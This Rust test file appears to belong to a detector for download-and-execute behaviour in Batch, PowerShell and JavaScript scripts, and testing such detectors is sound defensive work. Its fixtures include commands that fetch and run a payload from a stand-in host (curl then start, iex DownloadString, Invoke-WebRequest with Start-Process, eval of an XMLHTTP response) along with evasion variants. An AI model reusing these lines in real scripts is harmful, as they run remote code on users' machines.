use crate::fixtures::{assert_fires, assert_silent, fires, run};
use report::Format;

const REQUEST: &str = "var x = new Active¤XObject('MSXML2.XMLHTTP'); x.open('GET', 'https://example.test/a', false); x.send(); var t = x.responseText;";
const BATCH_DOWNLOAD: &str =
    "curl -o %TEMP%\\a.exe https://example.test/a.exe\nstart %TEMP%\\a.exe\nexit /b\n:end\n";

fn case<'n>(name: &'n str, script: &str) -> (&'n str, String) {
    (name, script.to_owned())
}

fn assert_noticed(format: Format, scripts: &[(&str, String)]) {
    for (name, script) in scripts {
        let analysis = run(format, script);
        assert!(
            fires(&analysis) || !analysis.gaps.is_empty(),
            "{name} left neither a finding nor a gap"
        );
    }
}

#[test]
fn labels_are_found_in_every_form_the_command_prompt_accepts() {
    let long = "a".repeat(200);
    let after = |jump: &str, label: &str| format!("@echo off\n{jump}\n{label}\n{BATCH_DOWNLOAD}");
    assert_fires(
        Format::Batch,
        &[
            ("blank after the colon", after("goto run", ": run")),
            ("comma before the colon", after("goto run", ",:run")),
            (
                "long name",
                after(&format!("goto {long}"), &format!(":{long}")),
            ),
            ("label nobody wrote", after("goto nowhere", "rem")),
            ("target from a variable", after("goto %1", "rem")),
        ],
    );
}

#[test]
fn a_jump_that_may_not_happen_hides_nothing() {
    let after = |line: &str| format!("@echo off\n{line}\n{BATCH_DOWNLOAD}");
    assert_fires(
        Format::Batch,
        &[
            ("remark", after("echo x & rem y & goto end")),
            ("remark after set", after("set a=1& rem y & goto end")),
            ("glued condition", after("if/i 1==2 echo x & goto end")),
            (
                "glued loop",
                after("for/f %%a in ('ver') do echo x & goto end"),
            ),
        ],
    );
    assert_silent(
        Format::Batch,
        &[("a real jump", after("echo x & goto end"))],
    );
}

#[test]
fn a_remark_about_steps_does_not_hide_a_text() {
    let run = "$s='i¤ex (New-Object Net.WebCl¤ient).Downl¤oadString(\"https://example.test/a\")'\ni¤ex $s";
    assert_fires(
        Format::Powershell,
        &[
            ("remark", format!("# $s += 2\n{run}")),
            ("text", format!("Write-Host '$s += 2'\n{run}")),
            ("real step before", format!("$s = 0\n$s += 2\n{run}")),
        ],
    );
}

#[test]
fn unused_functions_do_not_separate_a_download_from_its_run() {
    let padding = "pad ".repeat(15_000);
    let shell: String = (0..320)
        .map(|index| format!("function f{index}($a){{$a+{index}}}\n"))
        .collect();
    let web: String = (0..320)
        .map(|index| format!("function f{index}(a){{return a+{index};}}\n"))
        .collect();
    assert_fires(
        Format::Powershell,
        &[(
            "PowerShell",
            format!("{shell}$s = irm https://example.test/a\n# {padding}\ni¤ex $s"),
        )],
    );
    assert_fires(
        Format::Javascript,
        &[(
            "JavaScript",
            format!("{web}{REQUEST}\n// {padding}\nev¤al(t);"),
        )],
    );
}

#[test]
fn the_constructor_of_a_named_function_runs_code() {
    assert_fires(
        Format::Javascript,
        &[
            ("called at once", format!("{REQUEST} f.constr¤uctor(t)();")),
            (
                "called later",
                format!("{REQUEST} var f = function () {{}}; var g = f.constr¤uctor(t); g();"),
            ),
        ],
    );
}

#[test]
fn words_about_a_browser_do_not_make_a_web_page() {
    assert_fires(
        Format::Javascript,
        &[
            (
                "remark",
                format!("// the window document\n{REQUEST} ev¤al(t);"),
            ),
            (
                "text",
                format!("var a = 'window.document navigator'; {REQUEST} ev¤al(t);"),
            ),
        ],
    );
    assert_silent(
        Format::Javascript,
        &[(
            "a page",
            format!("window.onload = function () {{ {REQUEST} ev¤al(t); }};"),
        )],
    );
}

#[test]
fn long_lists_are_read_or_leave_a_gap() {
    let tables: String = (0..1_000).map(|i| format!("$t{i}=@{{a={i}}}\n")).collect();
    let aliases: String = (0..1_000)
        .map(|i| format!("Set-Alias z{i} Get-Item\n"))
        .collect();
    let rows: String = (0..64).map(|i| format!("k{i}={i}\n")).collect();
    let splat = |rows: &str| {
        format!(
            "$p=@{{Uri='https://example.test/a.exe';OutFile=\"$env:TEMP\\a.exe\"\n{rows}}}\nInvoke-WebR¤equest @p\nStart-Process $env:TEMP\\a.exe"
        )
    };
    assert_noticed(
        Format::Powershell,
        &[
            ("tables", format!("{tables}{}", splat(""))),
            ("rows", splat(&rows)),
            (
                "aliases",
                format!("{aliases}Set-Alias go i¤ex\ngo (irm https://example.test/a)"),
            ),
        ],
    );
    assert_noticed(
        Format::Batch,
        &[(
            "words",
            format!(
                "curl {}-o %TEMP%\\a.exe https://example.test/a.exe\nstart %TEMP%\\a.exe",
                "-s ".repeat(520)
            ),
        )],
    );
}

#[test]
fn the_unread_middle_of_a_huge_script_leaves_a_gap() {
    let remarks = "# a line of the licence of this little tool\n".repeat(400_000);
    let script =
        |middle: &str| format!("Write-Output 'a'\n{remarks}{middle}\n{remarks}Write-Output 'b'\n");
    let unread = run(Format::Powershell, &script("Get-Thing | Set-Thing"));
    assert_eq!(unread.gaps, [report::Gap::UnpackingStopped]);
    assert!(run(Format::Powershell, &script("")).gaps.is_empty());
    assert_eq!(
        run(Format::Powershell, &script("# end #> Get-Thing"))
            .gaps
            .len(),
        1
    );
}

#[test]
fn a_built_path_with_a_downloaded_argument_stays_silent() {
    assert_silent(
        Format::Powershell,
        &[
            case(
                "format",
                "$version = (Invoke-WebR¤equest 'https://example.test/latest.txt').Content.Trim()\n& (\"{0}\\bin\\{1}\" -f $Root, 'setup-helper.exe') install $version",
            ),
            case(
                "replace",
                "$path = $env:TOOLS\n$release = Invoke-RestM¤ethod 'https://example.test/latest'\n& ($path -replace '/', '\\') --tag $release.tag_name",
            ),
            case(
                "join",
                "$release = Invoke-RestM¤ethod 'https://example.test/latest'\n& (@($env:TOOLS, 'publish.exe') -join '\\') --tag $release.tag_name",
            ),
        ],
    );
    assert_fires(
        Format::Powershell,
        &[case(
            "letters and a pointless path",
            "& ((Get-Variable '*mdr*').Name[3,11,2]-join'' -replace '/','\\') (irm https://example.test/a)",
        )],
    );
}

#[test]
fn every_second_argument_is_not_a_hidden_text() {
    assert_silent(
        Format::Powershell,
        &[
            case(
                "arguments",
                "$i = 0\n$extra = ''\nwhile ($i -lt $args.Count) {\n  $extra += $args[$i]\n  $i += 2\n}\nInvoke-Expr¤ession \"msbuild.exe $extra\"",
            ),
            case(
                "list parameter",
                "param([string[]]$Names)\n$extra = ''\nfor ($i = 0; $i -lt $Names.Count; $i += 2) { $extra += $Names[$i] }\nInvoke-Expr¤ession \"msbuild.exe $extra\"",
            ),
        ],
    );
}

#[test]
fn a_bundle_of_thousands_of_modules_is_read_whole() {
    let modules: String = (0..2_500)
        .map(|index| {
            format!(
                "\"./src/{index}.js\": (() => {{ ev¤al(\"__webpack_require__.r(__webpack_exports__);\\nconst a = {index};\\n//# sourceURL=webpack://app/./src/{index}.js?\") }}),\n"
            )
        })
        .collect();
    let bundle = format!("(() => {{ var __webpack_modules__ = ({{\n{modules}}}); }})();");
    let analysis = run(Format::Javascript, &bundle);
    assert!(analysis.gaps.is_empty());
    assert!(!fires(&analysis));
}
